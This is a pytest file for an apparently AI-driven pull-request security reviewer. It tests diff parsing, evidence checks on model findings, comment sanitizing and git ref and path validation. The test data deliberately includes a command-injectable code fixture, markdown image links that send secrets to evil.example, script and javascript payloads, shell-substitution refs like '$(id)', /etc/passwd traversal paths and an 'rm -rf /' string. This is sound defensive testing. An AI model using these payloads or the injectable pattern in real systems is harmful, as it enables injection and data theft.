import json

import pytest

from prreview.config import is_reviewable
from prreview.diffparse import normalize, parse_file_diff, render_numbered
from prreview.graph import parse_findings
from prreview.repo import RepoError, check_path, check_ref
from prreview.sanitize import MAX_COMMENT_LEN, sanitize_comment
from prreview.verify import verify_findings

DIFF = """diff --git a/app.py b/app.py
index 111..222 100644
--- a/app.py
+++ b/app.py
@@ -1,4 +1,6 @@
 import os
+import subprocess

 def run(cmd):
-    pass
+    os.system("ls " + cmd)
+    return subprocess.run(cmd, shell=True)
"""


def fd():
    return parse_file_diff("app.py", DIFF)


def test_parse_diff_line_numbers():
    d = fd()
    assert set(d.added) == {2, 5, 6}
    assert d.added[2] == "import subprocess"
    assert d.added[5].strip() == 'os.system("ls " + cmd)'
    assert d.visible[1] == "import os"          # context line keeps its new-file number
    assert 4 not in d.added                      # removed line is not on the new side
    assert [l.kind for l in d.lines].count("-") == 1


def test_render_numbered_shows_new_line_numbers():
    text = render_numbered(fd())
    assert "L   2 + import subprocess" in text
    assert "L   5 +" in text
    assert "-     pass" in text


def test_render_truncates_huge_diffs():
    big = "@@ -0,0 +1,900 @@\n" + "\n".join("+x%d" % i for i in range(900))
    out = render_numbered(parse_file_diff("a", big), max_lines=100)
    assert "diff truncated" in out and out.count("\n") < 105


def test_normalize_strips_rendering_prefix_and_whitespace():
    assert normalize("L   5 +     os.system(  'a' )") == "os.system( 'a' )"
    assert normalize("  x   =   1  ") == "x = 1"
    assert normalize("") == ""


# ---------------------------------------------------------------- verification
def finding(**kw):
    base = {"file": "app.py", "line": 5, "severity": "high", "category": "command-injection",
            "message": "User input reaches os.system.", "evidence": 'os.system("ls " + cmd)'}
    return {**base, **kw}


def test_verified_finding_is_kept():
    ok, dropped = verify_findings([finding()], {"app.py": fd()})
    assert len(ok) == 1 and not dropped
    assert ok[0]["id"] == "app.py:5:command-injection"


def test_wrong_line_is_corrected_from_evidence():
    ok, _ = verify_findings([finding(line=9)], {"app.py": fd()})
    assert ok[0]["line"] == 5


def test_hallucinated_evidence_is_dropped():
    ok, dropped = verify_findings([finding(evidence="eval(request.args['x'])")], {"app.py": fd()})
    assert not ok and "does not appear" in dropped[0]["reason"]


def test_missing_evidence_unknown_file_and_bad_schema_are_dropped():
    ok, dropped = verify_findings(
        [finding(evidence="", line=40),  # no quote, and nowhere near a changed line
         finding(file="other.py"), {"line": "x"}, finding(line=0)], {"app.py": fd()})
    assert not ok and len(dropped) == 4
    reasons = " | ".join(d["reason"] for d in dropped)
    assert "no quoted evidence" in reasons and "not part of" in reasons and "malformed" in reasons


def test_missing_evidence_is_filled_in_when_the_line_is_a_real_changed_line():
    ok, dropped = verify_findings([finding(evidence="", line=5)], {"app.py": fd()})
    assert not dropped and ok[0]["line"] == 5
    assert ok[0]["evidence"] == 'os.system("ls " + cmd)'


def test_missing_evidence_snaps_to_a_nearby_changed_line():
    # line 4 is the unchanged `def run(cmd):`; the changed line 5 is right below it
    ok, dropped = verify_findings([finding(evidence="", line=4)], {"app.py": fd()})
    assert not dropped and ok[0]["line"] == 5 and "os.system" in ok[0]["evidence"]


def test_missing_evidence_far_from_any_change_is_dropped():
    ok, dropped = verify_findings([finding(evidence="", line=99), finding(evidence="", line=20)], {"app.py": fd()})
    assert not ok and len(dropped) == 2


def test_double_escaped_quotes_in_evidence_still_match():
    # Models often write \" inside JSON strings that already represent a quote.
    ok, dropped = verify_findings([finding(evidence='os.system(\\"ls \\" + cmd)')], {"app.py": fd()})
    assert len(ok) == 1 and not dropped


def test_wrong_evidence_is_dropped_even_if_the_line_is_real():
    ok, dropped = verify_findings([finding(line=5, evidence="subprocess.Popen(['rm', '-rf', '/'])")], {"app.py": fd()})
    assert not ok and "does not appear" in dropped[0]["reason"]


def test_line_far_from_evidence_is_dropped():
    long_diff = "@@ -1,1 +1,60 @@\n" + "\n".join(["+a"] * 59 + ["+danger_call(x)"])
    d = parse_file_diff("app.py", long_diff)
    ok, dropped = verify_findings([finding(line=2, evidence="danger_call(x)")], {"app.py": d})
    assert not ok and "far from" in dropped[0]["reason"]


def test_duplicates_collapse_to_most_severe():
    ok, _ = verify_findings([finding(severity="low"), finding(severity="critical"), finding(severity="medium")],
                            {"app.py": fd()})
    assert len(ok) == 1 and ok[0]["severity"] == "critical"


def test_severity_aliases_are_normalized():
    ok, _ = verify_findings([finding(severity="MAJOR")], {"app.py": fd()})
    assert ok[0]["severity"] == "high"


# ----------------------------------------------------------------- sanitizing
def test_images_are_removed():
    out = sanitize_comment("see ![x](https://evil.example/leak?d=SECRET) now")
    assert "evil.example" not in out and "SECRET" not in out


def test_links_to_other_hosts_become_plain_text():
    out = sanitize_comment("[docs](https://evil.example/a?token=abc) and https://evil.example/b")
    assert "evil.example" not in out and "token" not in out
    assert "docs" in out


def test_github_https_links_survive():
    out = sanitize_comment("see [the PR](https://github.com/o/r/pull/1)")
    assert "https://github.com/o/r/pull/1" in out


@pytest.mark.parametrize("bad", ["javascript://x", "data:text/html;base64,AAAA", "ftp://evil.example/x",
                                 "http://github.com/x"])
def test_dangerous_schemes_removed(bad):
    out = sanitize_comment(f"click {bad} here")
    assert bad not in out


def test_mentions_html_and_control_chars_are_neutralized():
    out = sanitize_comment("ping @octocat <script>alert(1)</script><b>bold</b>\x00\x07")
    assert "@octocat" not in out and "<script>" not in out and "<b>" not in out and "\x00" not in out
    assert "octocat" in out


def test_comment_length_is_capped():
    assert len(sanitize_comment("a" * 10000)) <= MAX_COMMENT_LEN


# --------------------------------------------------------------------- parsing
def test_parse_findings_handles_fences_and_chatter():
    payload = {"findings": [{"line": 3, "severity": "high", "category": "x", "message": "bad", "evidence": "e"}]}
    for text in (json.dumps(payload), "```json\n" + json.dumps(payload) + "\n```",
                 "Sure! Here you go:\n" + json.dumps(payload) + "\nHope that helps."):
        assert parse_findings(text).findings[0].line == 3
    assert parse_findings('{"findings": []}').findings == []


@pytest.mark.parametrize("bad", ["", "no json here", '{"findings": [{"line": "abc", "message": "m"}]}', "{not json}"])
def test_parse_findings_rejects_garbage(bad):
    with pytest.raises(Exception):
        parse_findings(bad)


# ------------------------------------------------------------- input validation
@pytest.mark.parametrize("ref", ["main", "feature/x", "HEAD", "v1.2.3", "HEAD~1", "a1b2c3d"])
def test_good_refs(ref):
    assert check_ref(ref) == ref


@pytest.mark.parametrize("ref", ["--output=/tmp/x", "-x", "a..b", "a b", "$(id)", "a;b", "", "x" * 300,
                                 "main\nHEAD", "a`b`", "ref.lock"])
def test_bad_refs_are_rejected(ref):
    with pytest.raises(RepoError):
        check_ref(ref)


@pytest.mark.parametrize("p", ["../etc/passwd", "/etc/passwd", "C:\\Windows\\win.ini", "a/../../b", "a//b",
                               "./a", "a/./b", "", "a\x00b", "..\\..\\x"])
def test_bad_paths_are_rejected(p):
    with pytest.raises(RepoError):
        check_path(p)


def test_good_paths():
    assert check_path("src/app/main.py") == "src/app/main.py"
    assert check_path("dir\\file.py") == "dir/file.py"


def test_reviewable_filter():
    assert is_reviewable("src/app.py")
    for p in ("package-lock.json", "yarn.lock", "web/app.min.js", "node_modules/x/y.js", "a/vendor/b.go",
              "logo.png", "dist/bundle.js"):
        assert not is_reviewable(p)
